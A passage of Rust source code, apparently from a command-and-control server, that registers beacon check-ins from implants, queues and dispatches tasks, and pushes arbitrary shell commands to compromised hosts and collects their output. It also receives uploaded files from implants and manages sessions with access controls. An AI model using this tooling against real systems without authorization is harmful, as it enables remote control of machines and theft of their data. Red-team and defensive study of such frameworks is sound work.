                };
                let command = task
                    .get("payload")
                    .and_then(|payload| payload.get("command"))
                    .and_then(Value::as_str)
                    .unwrap_or_default();
                if command.is_empty() {
                    let _ = apply_beacon_result(
                        &runtime,
                        &json!({"task_id": task["id"], "success": false, "error": "legacy shell supports command tasks only"}),
                    ).await;
                    continue;
                }
                let task_id = task["id"].as_str().unwrap_or_default();
                let marker = format!("__CSAI_DONE_{}__", Uuid::new_v4().simple());
                let script = format!("{command}; printf '\\n{marker}\\n'\n");
                stream.write_all(script.as_bytes()).await.map_err(|error| ApiError::BadRequest(error.to_string()))?;
                let mut output = Vec::new();
                let mut chunk = [0u8; 4096];
                let read = tokio::time::timeout(Duration::from_secs(60), async {
                    loop {
                        let count = stream.read(&mut chunk).await?;
                        if count == 0 {
                            break;
                        }
                        output.extend_from_slice(&chunk[..count]);
                        if String::from_utf8_lossy(&output).contains(&marker) {
                            break;
                        }
                    }
                    Ok::<(), std::io::Error>(())
                }).await;
                let text_output = String::from_utf8_lossy(&output).replace(&marker, "");
                let success = read.is_ok();
                let _ = apply_beacon_result(
                    &runtime,
                    &json!({
                        "task_id": task_id,
                        "success": success,
                        "output": text_output,
                        "error": if success { "" } else { "legacy shell command timed out" },
                    }),
                ).await;
            }
        }
    }
    let _ = sqlx::query("UPDATE c2_sessions SET status = 'dead' WHERE id = ?")
        .bind(&session_id)
        .execute(runtime.app.db.pool())
        .await;
    Ok(())
}

async fn beacon_checkin(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    body: Body,
) -> Result<Response, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized("invalid implant credentials".into()));
    }
    let (mut payload, encrypted) =
        decode_beacon_json(&runtime, &headers, body, 1024 * 1024).await?;
    let implant_uuid = beacon_implant_uuid(&runtime, &headers, &payload);
    if implant_uuid.len() > 256 {
        return Err(ApiError::BadRequest("implant_uuid is too long".into()));
    }
    bind_http_identity(&runtime, &implant_uuid, &headers).await?;
    payload["implant_uuid"] = Value::String(implant_uuid);
    let mut response =
        ingest_beacon_checkin(runtime.clone(), &headers, payload, !encrypted).await?;
    let sleep_seconds = response
        .get("sleep_seconds")
        .and_then(Value::as_i64)
        .unwrap_or(5);
    let jitter_percent = response
        .get("jitter_percent")
        .and_then(Value::as_i64)
        .unwrap_or(0);
    response["next_sleep"] = json!(sleep_seconds);
    response["next_jitter"] = json!(jitter_percent);
    response["server_time"] = json!(chrono::Utc::now().timestamp_millis());
    encoded_response(&runtime, encrypted, response)
}

async fn ingest_beacon_checkin(
    runtime: BeaconRuntime,
    headers: &HeaderMap,
    payload: Value,
    consume_task: bool,
) -> Result<Value, ApiError> {
    let implant_uuid = text(&payload, "implant_uuid");
    let implant_uuid = if implant_uuid.is_empty() {
        text(&payload, "uuid")
    } else {
        implant_uuid
    };
    let implant_uuid = if implant_uuid.is_empty() {
        let user_agent = headers
            .get(header::USER_AGENT)
            .and_then(|value| value.to_str().ok())
            .unwrap_or_default();
        let session_token = headers
            .get("x-session-token")
            .and_then(|value| value.to_str().ok())
            .unwrap_or_default();
        let digest = hex::encode(Sha256::digest(
            format!("{}{}{}", runtime.listener_id, user_agent, session_token).as_bytes(),
        ));
        format!("http_{}", &digest[..24])
    } else {
        implant_uuid
    };
    if implant_uuid.len() > 256 {
        return Err(ApiError::BadRequest("implant_uuid is too long".into()));
    }
    let hostname = text(&payload, "hostname");
    let username = text(&payload, "username");
    let os = text(&payload, "os");
    let arch = text(&payload, "arch");
    let pid = payload.get("pid").and_then(Value::as_i64).unwrap_or(0);
    let process_name = text(&payload, "process_name");
    let is_admin = payload
        .get("is_admin")
        .and_then(Value::as_bool)
        .unwrap_or(false) as i64;
    let internal_ip = text(&payload, "internal_ip");
    let external_ip = text(&payload, "external_ip");
    let user_agent = text(&payload, "user_agent");
    let sleep_seconds = payload
        .get("sleep_seconds")
        .and_then(Value::as_i64)
        .unwrap_or(5)
        .clamp(1, 86_400);
    let jitter_percent = payload
        .get("jitter_percent")
        .and_then(Value::as_i64)
        .unwrap_or(0)
        .clamp(0, 100);
    let metadata = payload
        .get("metadata")
        .filter(|value| value.is_object())
        .cloned()
        .unwrap_or_else(|| json!({}))
        .to_string();
    let now = sqlite_time_now();
    let existing = sqlx::query(
        "SELECT id, sleep_seconds, jitter_percent FROM c2_sessions WHERE listener_id = ? AND implant_uuid = ?",
    )
    .bind(&runtime.listener_id)
    .bind(&implant_uuid)
    .fetch_optional(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let (session_id, effective_sleep, effective_jitter) = if let Some(existing) = existing {
        let session_id = existing.get::<String, _>("id");
        let effective_sleep = existing.get::<i64, _>("sleep_seconds");
        let effective_jitter = existing.get::<i64, _>("jitter_percent");
        sqlx::query(
            "UPDATE c2_sessions SET hostname = COALESCE(NULLIF(?, ''), hostname), username = COALESCE(NULLIF(?, ''), username), os = COALESCE(NULLIF(?, ''), os), arch = COALESCE(NULLIF(?, ''), arch), pid = ?, process_name = COALESCE(NULLIF(?, ''), process_name), is_admin = ?, internal_ip = COALESCE(NULLIF(?, ''), internal_ip), external_ip = COALESCE(NULLIF(?, ''), external_ip), user_agent = COALESCE(NULLIF(?, ''), user_agent), status = 'active', last_check_in = ?, metadata_json = ? WHERE id = ?",
        )
        .bind(&hostname)
        .bind(&username)
        .bind(&os)
        .bind(&arch)
        .bind(pid)
        .bind(&process_name)
        .bind(is_admin)
        .bind(&internal_ip)
        .bind(&external_ip)
        .bind(&user_agent)
        .bind(&now)
        .bind(&metadata)
        .bind(&session_id)
        .execute(runtime.app.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        (session_id, effective_sleep, effective_jitter)
    } else {
        if let Some(other_listener) = sqlx::query_scalar::<_, String>(
            "SELECT listener_id FROM c2_sessions WHERE implant_uuid = ?",
        )
        .bind(&implant_uuid)
        .fetch_optional(runtime.app.db.pool())
        .await
        .map_err(DatabaseError::from)?
            && other_listener != runtime.listener_id
        {
            return Err(ApiError::Conflict(
                "session belongs to another listener".into(),
            ));
        }
        let session_id = new_id("s");
        sqlx::query(
            "INSERT INTO c2_sessions (id, listener_id, implant_uuid, hostname, username, os, arch, pid, process_name, is_admin, internal_ip, external_ip, user_agent, sleep_seconds, jitter_percent, status, first_seen_at, last_check_in, metadata_json, note) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'active', ?, ?, ?, '')",
        )
        .bind(&session_id)
        .bind(&runtime.listener_id)
        .bind(&implant_uuid)
        .bind(if hostname.is_empty() { "unknown" } else { &hostname })
        .bind(&username)
        .bind(if os.is_empty() { "unknown" } else { &os })
        .bind(if arch.is_empty() { "unknown" } else { &arch })
        .bind(pid)
        .bind(&process_name)
        .bind(is_admin)
        .bind(&internal_ip)
        .bind(&external_ip)
        .bind(&user_agent)
        .bind(sleep_seconds)
        .bind(jitter_percent)
        .bind(&now)
        .bind(&now)
        .bind(&metadata)
        .execute(runtime.app.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        (session_id, sleep_seconds, jitter_percent)
    };
    let (task, has_tasks) = if consume_task {
        let task = take_next_task(&runtime.app, &session_id).await?;
        let has_tasks = task.is_some();
        (task, has_tasks)
    } else {
        let queued = sqlx::query_scalar::<_, i64>(
            "SELECT COUNT(*) FROM c2_tasks WHERE session_id = ? AND status = 'queued'",
        )
        .bind(&session_id)
        .fetch_one(runtime.app.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        (None, queued > 0)
    };
    emit_event(
        &runtime.app,
        "info",
        "session",
        Some(&session_id),
        task.as_ref().and_then(|value| value["id"].as_str()),
        "beacon checked in",
        json!({"listener_id": runtime.listener_id, "has_tasks": has_tasks}),
    )
    .await;
    let mut response = json!({
        "session_id": session_id,
        "sleep_seconds": effective_sleep,
        "jitter_percent": effective_jitter,
        "has_tasks": has_tasks,
    });
    if let Some(task) = task {
        response["task"] = task;
    }
    Ok(response)
}

async fn take_next_task(app: &AppState, session_id: &str) -> Result<Option<Value>, ApiError> {
    let now = sqlite_time_now();
    let row = sqlx::query(
        "UPDATE c2_tasks SET status = 'running', sent_at = COALESCE(sent_at, ?), started_at = COALESCE(started_at, ?) \
         WHERE id = (SELECT id FROM c2_tasks WHERE session_id = ? AND status = 'queued' AND COALESCE(approval_status, 'approved') = 'approved' ORDER BY created_at, id LIMIT 1) \
           AND status = 'queued' \
         RETURNING id, session_id, task_type, payload_json, status, result_text, result_blob_path, error, source, conversation_id, approval_status, created_at, sent_at, started_at, completed_at, duration_ms",
    )
    .bind(&now)
    .bind(&now)
    .bind(session_id)
    .fetch_optional(app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let Some(row) = row else {
        return Ok(None);
    };
    Ok(Some(task_json(&row)))
}

async fn beacon_tasks(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Response, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized("invalid implant credentials".into()));
    }
    let session_id = query
        .get("session_id")
        .map(String::as_str)
        .filter(|value| !value.is_empty())
        .ok_or_else(|| ApiError::BadRequest("session_id is required".into()))?;
    let implant_uuid = sqlx::query_scalar::<_, String>(
        "SELECT implant_uuid FROM c2_sessions WHERE id = ? AND listener_id = ?",
    )
    .bind(session_id)
    .bind(&runtime.listener_id)
    .fetch_optional(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("session not found".into()))?;
    if !verify_http_identity(&runtime, &implant_uuid, &headers).await? {
        return Err(ApiError::Unauthorized(
            "invalid implant session token".into(),
        ));
    }
    let tasks = take_task_envelopes(&runtime.app, session_id, 50).await?;
    let encrypted = !is_plaintext_client(&headers);
    encoded_response(&runtime, encrypted, json!({"tasks": tasks}))
}

async fn beacon_result(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    body: Body,
) -> Result<Response, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized("invalid implant credentials".into()));
    }
    let (payload, encrypted) =
        decode_beacon_json(&runtime, &headers, body, 64 * 1024 * 1024).await?;
    let task_id = required(&payload, "task_id")?;
    let implant_uuid = task_session_identity(&runtime, &task_id)
        .await?
        .ok_or_else(|| ApiError::NotFound("task not found".into()))?;
    if !verify_http_identity(&runtime, &implant_uuid, &headers).await? {
        return Err(ApiError::Unauthorized(
            "invalid implant session token".into(),
        ));
    }
    let response = apply_beacon_result(&runtime, &payload).await?;
    encoded_response(&runtime, encrypted, response)
}

async fn beacon_upload(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
    body: Body,
) -> Result<Response, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized("invalid implant credentials".into()));
    }
    let task_id = query
        .get("task_id")
        .map(String::as_str)
        .filter(|value| safe_task_id(value))
        .ok_or_else(|| ApiError::BadRequest("valid task_id is required".into()))?;
    let implant_uuid = task_session_identity(&runtime, task_id)
        .await?
        .ok_or_else(|| ApiError::NotFound("task not found".into()))?;
    if !verify_http_identity(&runtime, &implant_uuid, &headers).await? {
        return Err(ApiError::Unauthorized(
            "invalid implant session token".into(),
        ));
    }
    let (data, encrypted) = decode_beacon_upload(&runtime, &headers, body).await?;
    let directory = payload_dir(&runtime.app).join("uploads");
    tokio::fs::create_dir_all(&directory)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let path = directory.join(format!("{task_id}.bin"));
    let size = data.len();
    crate::atomic_fs::write_atomic_async(path, data, false)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    encoded_response(&runtime, encrypted, json!({"ok": 1, "size": size}))
}

async fn beacon_file(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    Path(file_id): Path<String>,
) -> Result<Response, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized("invalid implant credentials".into()));
    }
    let file_id = file_id.trim_start_matches('/');
    let file_id = file_id.strip_suffix(".bin").unwrap_or(file_id);
    if !safe_task_id(file_id) {
        return Err(ApiError::NotFound("file not found".into()));
    }
    let mut authorized = false;
    for implant_uuid in file_identities(&runtime, file_id).await? {
        if verify_http_identity(&runtime, &implant_uuid, &headers).await? {
            authorized = true;
            break;
        }
    }
    if !authorized {
        return Err(ApiError::Unauthorized(
            "invalid implant session token".into(),
        ));
    }
    let data = tokio::fs::read(
        payload_dir(&runtime.app)
            .join("downstream")
            .join(format!("{file_id}.bin")),
    )
    .await
    .map_err(|_| ApiError::NotFound("file not found".into()))?;
    let encrypted = !is_plaintext_client(&headers);
    encoded_response(
        &runtime,
        encrypted,
        json!({
            "file_data": base64::engine::general_purpose::STANDARD.encode(data),
        }),
    )
}

async fn apply_beacon_result(runtime: &BeaconRuntime, payload: &Value) -> Result<Value, ApiError> {
    let task_id = required(payload, "task_id")?;
    let row = task_row(&runtime.app, &task_id).await?;
    let session_id = row.get::<String, _>("session_id");
    let belongs = sqlx::query_scalar::<_, i64>(
        "SELECT COUNT(*) FROM c2_sessions WHERE id = ? AND listener_id = ?",
    )
    .bind(&session_id)
    .bind(&runtime.listener_id)
    .fetch_one(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    if belongs == 0 {
        return Err(ApiError::NotFound("task not found".into()));
    }
    let current_status = row.get::<String, _>("status");
    if matches!(current_status.as_str(), "success" | "failed" | "cancelled") {
        return Ok(json!({
            "ok": true,
            "task_id": task_id,
            "status": current_status,
            "ignored": true,
        }));
    }
    let status = if let Some(success) = payload.get("success").and_then(Value::as_bool) {
        if success { "success" } else { "failed" }
    } else {
        match text(payload, "status").to_ascii_lowercase().as_str() {
            "success" | "completed" | "ok" => "success",
            "failed" | "error" => "failed",
            "cancelled" | "canceled" => "cancelled",
            _ => return Err(ApiError::BadRequest("invalid task result status".into())),
        }
    };
    let mut result_text = match payload.get("result").or_else(|| payload.get("output")) {
        Some(Value::String(value)) => value.clone(),
        Some(value) if !value.is_null() => value.to_string(),
        _ => text(payload, "result_text"),
    };
    if result_text.is_empty()
        && let Some(encoded) = payload.get("output_b64").and_then(Value::as_str)
        && let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(encoded.trim())
    {
        result_text = String::from_utf8_lossy(&bytes).into_owned();
    }
    let mut error_text = text(payload, "error");
    if error_text.is_empty()
        && let Some(encoded) = payload.get("error_b64").and_then(Value::as_str)
        && let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(encoded.trim())
    {
        error_text = String::from_utf8_lossy(&bytes).into_owned();
    }
    let duration_ms = payload
        .get("duration_ms")
        .and_then(Value::as_i64)
        .or_else(|| {
            let started = payload.get("started_at").and_then(Value::as_i64)?;
            let ended = payload.get("ended_at").and_then(Value::as_i64)?;
            (ended >= started).then_some(ended - started)
        })
        .unwrap_or(0)
        .max(0);
    let result_blob_path = if let Some(encoded) = payload.get("blob_b64").and_then(Value::as_str)
        && !encoded.trim().is_empty()
    {
        let suffix = normalized_blob_suffix(
            payload
                .get("blob_suffix")
                .and_then(Value::as_str)
                .unwrap_or_default(),
        )
        .ok_or_else(|| ApiError::BadRequest("invalid result blob suffix".into()))?;
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(encoded.trim())
            .map_err(|_| ApiError::BadRequest("invalid result blob encoding".into()))?;
        if !safe_task_id(&task_id) {
            return Err(ApiError::BadRequest("invalid task id".into()));
        }
        let directory = payload_dir(&runtime.app).join("results");
        tokio::fs::create_dir_all(&directory)
            .await
            .map_err(|error| ApiError::Internal(error.to_string()))?;
        let path = directory.join(format!("{task_id}{suffix}"));
        crate::atomic_fs::write_atomic_async(path.clone(), bytes, false)
            .await
            .map_err(|error| ApiError::Internal(error.to_string()))?;
        Some(path.to_string_lossy().to_string())
    } else {
        None
    };
    let now = sqlite_time_now();
    let updated = sqlx::query(
        "UPDATE c2_tasks SET status = ?, result_text = ?, result_blob_path = COALESCE(?, result_blob_path), error = ?, completed_at = ?, duration_ms = ? WHERE id = ? AND status NOT IN ('success','failed','cancelled')",
    )
    .bind(status)
    .bind(&result_text)
    .bind(result_blob_path.as_deref())
    .bind(if error_text.is_empty() { None } else { Some(error_text.as_str()) })
    .bind(&now)
    .bind(duration_ms)
    .bind(&task_id)
    .execute(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    if updated.rows_affected() == 0 {
        let terminal = task_row(&runtime.app, &task_id)
            .await
            .ok()
            .map(|row| row.get::<String, _>("status"))
            .unwrap_or(status.to_owned());
        return Ok(json!({
            "ok": true,
            "task_id": task_id,
            "status": terminal,
            "ignored": true,
        }));
    }
    emit_event(
        &runtime.app,
        if status == "success" {
            "info"
        } else {
            "warning"
        },
        "task",
        Some(&session_id),
        Some(&task_id),
        "task result received",
        json!({"status": status}),
    )
    .await;
    Ok(json!({"ok": true, "task_id": task_id, "status": status}))
}

async fn list_sessions(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let listener_id = query.get("listener_id").map(String::as_str).unwrap_or("");
    let status = query.get("status").map(String::as_str).unwrap_or("");
    let os = query.get("os").map(String::as_str).unwrap_or("");
    let search = query.get("search").map(String::as_str).unwrap_or("");
    let suspicious = matches!(
        query.get("suspicious").map(String::as_str),
        Some("1" | "true" | "yes")
    );
    let limit = query
        .get("limit")
        .and_then(|value| value.parse::<i64>().ok())
        .unwrap_or(200)
        .clamp(1, 1000);
    let rows = sqlx::query(
        "SELECT id, listener_id, implant_uuid, hostname, username, os, arch, pid, process_name, is_admin, internal_ip, external_ip, sleep_seconds, jitter_percent, status, first_seen_at, last_check_in, metadata_json, note FROM c2_sessions WHERE (? = '' OR listener_id = ?) AND (? = '' OR status = ?) AND (? = '' OR os = ?) AND (? = '' OR hostname LIKE ? OR username LIKE ? OR internal_ip LIKE ? OR external_ip LIKE ?) AND (? = 0 OR (status = 'dead' AND (hostname LIKE 'tcp_%' OR LOWER(COALESCE(username, '')) = 'unknown' OR COALESCE(pid, 0) = 0))) ORDER BY last_check_in DESC",
    )
    .bind(listener_id).bind(listener_id)
    .bind(status).bind(status)
    .bind(os).bind(os)
    .bind(search).bind(format!("%{search}%")).bind(format!("%{search}%")).bind(format!("%{search}%")).bind(format!("%{search}%"))
    .bind(i64::from(suspicious))
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        if authenticated.0.scope == "all"
            || authorize_listener_row(&state, &authenticated, &row.get::<String, _>("listener_id"))
                .await
                .is_ok()
        {
            visible.push(row);
            if visible.len() >= limit as usize {
                break;
            }
        }
    }
    Ok(Json(
        json!({ "sessions": visible.iter().map(session_json).collect::<Vec<_>>() }),
    ))
}

async fn session_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(
        "SELECT id, listener_id, implant_uuid, hostname, username, os, arch, pid, process_name, is_admin, internal_ip, external_ip, sleep_seconds, jitter_percent, status, first_seen_at, last_check_in, metadata_json, note FROM c2_sessions WHERE id = ?",
    )
    .bind(id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("session not found".into()))
}

async fn get_session(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_session_row(&state, &authenticated, &id).await?;
    let tasks = sqlx::query(
        "SELECT id, session_id, task_type, payload_json, status, result_text, result_blob_path, error, source, conversation_id, approval_status, created_at, sent_at, started_at, completed_at, duration_ms FROM c2_tasks WHERE session_id = ? ORDER BY created_at DESC LIMIT 20",
    )
    .bind(&id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({
        "session": session_json(&row),
        "tasks": tasks.iter().map(task_json).collect::<Vec<_>>(),
    })))
}

async fn delete_session(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    authorize_session_row(&state, &authenticated, &id).await?;
    sqlx::query("DELETE FROM c2_sessions WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "deleted": true })))
}

async fn delete_sessions(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let ids = string_ids(&payload)?;
    let mut deleted = 0_u64;
    for id in ids {
        authorize_session_row(&state, &authenticated, &id).await?;
        deleted += sqlx::query("DELETE FROM c2_sessions WHERE id = ?")
            .bind(id)
            .execute(state.db.pool())
            .await
            .map_err(DatabaseError::from)?
            .rows_affected();
    }
    Ok(Json(json!({ "deleted": deleted })))
}

fn string_ids(payload: &Value) -> Result<Vec<String>, ApiError> {
    let ids = payload
        .get("ids")
        .and_then(Value::as_array)
        .ok_or_else(|| ApiError::BadRequest("ids is required".into()))?
        .iter()
        .filter_map(Value::as_str)
        .map(str::to_owned)
        .collect::<Vec<_>>();
    if ids.is_empty() {
        Err(ApiError::BadRequest("ids is required".into()))
    } else {
        Ok(ids)
    }
}

async fn set_sleep(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    authorize_session_row(&state, &authenticated, &id).await?;
    let sleep_seconds = payload
        .get("sleep_seconds")
        .and_then(Value::as_i64)
        .unwrap_or(0);
    let jitter_percent = payload
        .get("jitter_percent")
        .and_then(Value::as_i64)
        .unwrap_or(-1);
    if sleep_seconds < 1 {
        return Err(ApiError::BadRequest("sleep_seconds must be >= 1".into()));
    }
    if !(0..=100).contains(&jitter_percent) {
        return Err(ApiError::BadRequest("jitter_percent must be 0-100".into()));
    }
    sqlx::query("UPDATE c2_sessions SET sleep_seconds = ?, jitter_percent = ? WHERE id = ?")
        .bind(sleep_seconds)
        .bind(jitter_percent)
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    let task_id = enqueue_task_row(
        &state,
        &id,
        "sleep",
        json!({"sleep_seconds": sleep_seconds, "jitter_percent": jitter_percent}),
        "manual",
        None,
    )
    .await
    .ok();
    Ok(Json(json!({
        "updated": true,
        "sleep_seconds": sleep_seconds,
        "jitter_percent": jitter_percent,
        "task_id": task_id,
    })))
}

async fn set_note(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    authorize_session_row(&state, &authenticated, &id).await?;
    let note = text(&payload, "note");
    if note.chars().count() > 2000 {
        return Err(ApiError::BadRequest(
            "note too long (max 2000 characters)".into(),
        ));
    }
    sqlx::query("UPDATE c2_sessions SET note = ? WHERE id = ?")
        .bind(&note)
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "updated": true, "note": note })))
}

fn task_select() -> &'static str {
    "SELECT id, session_id, task_type, payload_json, status, result_text, result_blob_path, error, source, conversation_id, approval_status, created_at, sent_at, started_at, completed_at, duration_ms FROM c2_tasks"
}

fn parameter_enabled(params: &HashMap<String, String>, key: &str) -> bool {
    params
        .get(key)
        .is_some_and(|value| matches!(value.trim(), "1" | "true" | "TRUE" | "True"))
}

fn valid_rfc3339_query(params: &HashMap<String, String>, key: &str) -> Option<String> {
    let value = params.get(key)?.trim();
    if value.is_empty() {
        return None;
    }
    chrono::DateTime::parse_from_rfc3339(value)
        .ok()
        .map(|_| value.to_owned())
}

fn push_c2_listener_access(
    query: &mut QueryBuilder<'_, Sqlite>,
    user_id: &str,
) {
    query.push(
        "COALESCE(l.owner_user_id, '') = ? \
         OR (COALESCE(l.project_id, '') <> '' \
             AND (EXISTS (SELECT 1 FROM projects p \
                          WHERE p.id = l.project_id AND COALESCE(p.owner_user_id, '') = ?) \
                  OR EXISTS (SELECT 1 FROM rbac_resource_assignments pa \
                             WHERE pa.user_id = ? AND pa.resource_type = 'project' \
                               AND pa.resource_id = l.project_id))) \
         OR EXISTS (SELECT 1 FROM rbac_resource_assignments ra \
                    WHERE ra.user_id = ? AND ra.resource_type = 'c2_listener' \
                      AND ra.resource_id = l.id)",
    );
    query
        .push_bind(user_id.to_owned())
        .push_bind(user_id.to_owned())
        .push_bind(user_id.to_owned())
        .push_bind(user_id.to_owned());
}

fn push_c2_task_where(
    query: &mut QueryBuilder<'_, Sqlite>,
    params: &HashMap<String, String>,
    authenticated: &Authenticated,
    include_list_filters: bool,
) {
    query.push(" WHERE 1 = 1");
    if include_list_filters {
        if let Some(session_id) = params
            .get("session_id")
            .map(|value| value.trim())
            .filter(|value| !value.is_empty())
        {
            query
                .push(" AND session_id = ")
                .push_bind(session_id.to_owned());
        }
        if let Some(status) = params
            .get("status")
            .map(|value| value.trim())
            .filter(|value| !value.is_empty())
        {
            query.push(" AND status = ").push_bind(status.to_owned());
        }
        if let Some(task_type) = params
            .get("task_type")
            .map(|value| value.trim())
            .filter(|value| !value.is_empty())
        {
            query
                .push(" AND task_type = ")
                .push_bind(task_type.to_owned());
        }
        if let Some(since) = valid_rfc3339_query(params, "since") {
            query
                .push(" AND julianday(created_at) >= julianday(")
                .push_bind(since)
                .push(")");
        }
    }
    let project_unassigned = parameter_enabled(params, "project_unassigned");
    let project_id = params
        .get("project_id")
        .map(|value| value.trim())
        .unwrap_or_default();
    if project_unassigned {
        query.push(
            " AND EXISTS (SELECT 1 FROM c2_sessions s \
                           JOIN c2_listeners l ON l.id = s.listener_id \
                           WHERE s.id = c2_tasks.session_id \
                             AND COALESCE(l.project_id, '') = '')",
        );
    } else if !project_id.is_empty() {
        query.push(
            " AND EXISTS (SELECT 1 FROM c2_sessions s \
                           JOIN c2_listeners l ON l.id = s.listener_id \
                           WHERE s.id = c2_tasks.session_id \
                             AND COALESCE(l.project_id, '') = ",
        );
        query
            .push_bind(project_id.to_owned())
            .push(")");
    }
    if authenticated.0.scope != "all" {
        let user_id = authenticated.0.user.id.trim();
        if user_id.is_empty() {
            query.push(" AND 1 = 0");
        } else {
            query.push(
                " AND EXISTS (SELECT 1 FROM c2_sessions s \
                               JOIN c2_listeners l ON l.id = s.listener_id \
                               WHERE s.id = c2_tasks.session_id AND (",
            );
            push_c2_listener_access(query, user_id);
            query.push("))");
        }
    }
}

fn push_c2_event_where(
    query: &mut QueryBuilder<'_, Sqlite>,
    params: &HashMap<String, String>,
    authenticated: &Authenticated,
) {
    query.push(" WHERE 1 = 1");
    for (key, column) in [("level", "level"), ("category", "category")] {
        if let Some(value) = params
            .get(key)
            .map(|value| value.trim())
            .filter(|value| !value.is_empty())
        {
            query
                .push(" AND ")
                .push(column)
                .push(" = ")
                .push_bind(value.to_owned());
        }
    }
    let project_unassigned = parameter_enabled(params, "project_unassigned");
    let project_id = params
        .get("project_id")
        .map(|value| value.trim())
        .unwrap_or_default();
    if project_unassigned || !project_id.is_empty() {
        let comparison = if project_unassigned {
            " = ''"
        } else {
            " = ?"
        };
        query.push(" AND (");
        query.push(
            "EXISTS (SELECT 1 FROM c2_sessions s \
                     JOIN c2_listeners l ON l.id = s.listener_id \
                     WHERE s.id = c2_events.session_id AND COALESCE(l.project_id, '')",
        );
        query.push(comparison);
        if !project_unassigned {
            query.push_bind(project_id.to_owned());
        }
        query.push(
            ") OR EXISTS (SELECT 1 FROM c2_tasks t \
                          JOIN c2_sessions s ON s.id = t.session_id \
                          JOIN c2_listeners l ON l.id = s.listener_id \
                          WHERE t.id = c2_events.task_id AND COALESCE(l.project_id, '')",
        );
        query.push(comparison);
        if !project_unassigned {
            query.push_bind(project_id.to_owned());
        }
        query.push(
            ") OR EXISTS (SELECT 1 FROM c2_listeners l \
                          WHERE json_valid(c2_events.data_json) \
                            AND l.id = json_extract(c2_events.data_json, '$.listener_id') \
                            AND COALESCE(l.project_id, '')",
        );
        query.push(comparison);
        if !project_unassigned {
            query.push_bind(project_id.to_owned());
        }
        query.push("))");
    }
    for key in ["session_id", "task_id"] {
        if let Some(value) = params
            .get(key)
            .map(|value| value.trim())
            .filter(|value| !value.is_empty())
        {
            query
                .push(" AND ")
                .push(key)
                .push(" = ")
                .push_bind(value.to_owned());
        }
    }
    if let Some(since) = valid_rfc3339_query(params, "since") {
        query
            .push(" AND julianday(created_at) >= julianday(")
            .push_bind(since)
            .push(")");
    }
    if authenticated.0.scope != "all" {
        let user_id = authenticated.0.user.id.trim();
        if user_id.is_empty() {
            query.push(" AND 1 = 0");
        } else {
            query.push(" AND (");
            query.push(
                "EXISTS (SELECT 1 FROM c2_sessions s \
                         JOIN c2_listeners l ON l.id = s.listener_id \
                         WHERE s.id = c2_events.session_id AND (",
            );
            push_c2_listener_access(query, user_id);
            query.push(
                ")) OR EXISTS (SELECT 1 FROM c2_tasks t \
                               JOIN c2_sessions s ON s.id = t.session_id \
                               JOIN c2_listeners l ON l.id = s.listener_id \
                               WHERE t.id = c2_events.task_id AND (",
            );
            push_c2_listener_access(query, user_id);
            query.push(
                ")) OR EXISTS (SELECT 1 FROM c2_listeners l \
                               WHERE json_valid(c2_events.data_json) \
                                 AND l.id = json_extract(c2_events.data_json, '$.listener_id') \
                                 AND (",
            );
            push_c2_listener_access(query, user_id);
            query.push(")))");
        }
    }
}

async fn list_tasks(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(params): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
